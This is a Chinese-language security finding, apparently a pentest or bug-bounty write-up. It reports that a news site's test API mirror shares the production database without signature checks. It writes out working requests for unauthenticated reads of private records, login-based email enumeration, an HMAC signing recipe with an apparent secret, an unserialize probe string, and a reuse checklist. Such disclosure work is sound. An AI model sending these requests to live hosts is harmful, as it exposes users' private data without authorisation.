# 测试镜像与生产同库、却取消了 App-Key 签名门

## 结论
`test-web-api.<brand>.news` 与 `api.<brand>.cn` 是**同一份代码 + 同一套生产数据库**，但镜像侧没有挂生产侧的
App-Key / HMAC 签名中间件。结果是：任何匿名请求都能读到生产库里 `type=1`（仅自己可见）的文库元数据，
并可用登录口文案差枚举生产用户邮箱。

价值不是单条数据，而是**放大器**：镜像上未来任何鉴权绕过 / IDOR / 反序列化都直接作用于生产数据。

## 前置条件
- 零凭证：无账号、无 token、无 App-Key、无签名、无 Cookie。
- 网络：直连目标（`curl --noproxy '*'` 或 requests `trust_env=False`）。走 mitm 代理会得到假 200/假 JSON。
- 入口：`https://test-web-api.<brand>.news/v2/library/info?id=<ID>`

## 一、未签名直读生产私密文库
```
GET /v2/library/info?id=192633 HTTP/2
Host: test-web-api.theblockbeats.news
User-Agent: <任意浏览器 UA>
```
响应（HTTP/2 200，1415 字节）：
```json
{"code":0,"msg":"获取文库详情成功","data":{"info":{
  "id":192633,"title":"<REDACTED_TITLE>","type":1,
  "user_id":152479,"nickname":"<REDACTED_NICKNAME>"}}}
```
`type=1` 即「仅自己可见」。换 id 可读其他用户：`192634→user_id=152480`、`118092→user_id=443`。

## 二、生产侧同一接口强制签名（证明镜像门被摘掉，而不是接口本就公开）
```
GET /v2/library/info?id=192633 HTTP/2
Host: api.blockbeats.cn
（无 X-App-Key / X-Timestamp / X-Nonce / X-Signature）
→ HTTP/2 200 {"code":40101,"message":"Invalid App Key"}
```
按 kb#27980 复现签名后：
```
X-App-Key: bb_demo_app
X-Timestamp: <ms>
X-Nonce: <16 位>
X-Signature: HMAC-SHA256("GET|/v2/library/info|<ts>|<nonce>|id=192633", bb_demo_secret_2026_01)
→ HTTP/2 200, 1415B
```

## 三、判据：两侧响应逐字节相同 ⇒ 同一条生产记录
| id | 镜像 md5 | 生产(签名) md5 |
|---|---|---|
| 192633 | ba84f9c51fa45e53520a6cb6fc448b4d | ba84f9c51fa45e53520a6cb6fc448b4d |
| 192634 | 4df1d563… | 4df1d563… |
| 118092 | 6676264f… | 6676264f… |

且 `192633/192634` 的 `add_time=1794969340 / 1794970377` 是**本任务期新建**的记录
→ 同一实时生产库，不是快照、不是脱敏副本。

## 四、同一代码库 / 同框架版本
```
GET /v1/captcha HTTP/2
Host: test-web-api.theblockbeats.news
→ HTTP/2 500，ThinkPHP V6.1.4 生产模式错误页
   md5 = 935ae5069d56f890fc75338ccc3d8317
```
与生产 `/v2/captcha` 的 500 页 md5 **完全相同** → 同 code base、同框架版本、`app_debug` 关闭。

## 五、登录口文案差 → 生产用户邮箱存在性枚举
```
POST /v1/user/login HTTP/2
Host: test-web-api.theblockbeats.news
Content-Type: application/json

{"email":"nobody@example.invalid","password":"x"}
→ {"code":-1,"msg":"邮箱输入错误，未查询到用户信息"}      # 不存在

{"email":"<REDACTED_EMAIL>","password":"x"}
→ {"code":-1,"msg":"密码无效，请重新输入"}                 # 已存在
```
合规边界：每个邮箱只发 1 次、口令固定填无效值，不做口令猜测、不做撞库。

## 六、阴性边界（该镜像不是写/执行入口）
- `POST /v1/library/add`、`/v1/collection/add`、`/v1/user/editInfo`、`/v1/upload` 空体
  → `{"code":10002,"msg":"token未找到"}`（写端点仍要 token，未失守）
- 16 组 `O:11:"think\Model":0:{}` 类 unserialize oracle 与 benign 串**无差分**
- `/.env` 等配置路径全部 nginx 404

## 复用要点
1. 先枚举 test/demo/dev/staging/uat/preview 前缀的 API 子域（注意主域可能是兄弟 TLD）。
2. 定性三件套缺一不可：**镜像 200 带业务数据** + **生产同路径 40101/401** + **两侧响应 md5 相同**。
3. 用 `add_time` 是否落在近期来区分"实时生产库"与"快照副本"。
4. 500 页 md5 相同是"同代码库 + 同框架版本"最便宜的旁证。
5. 只读、单发、命中即停；不要对写端点做带体的试探。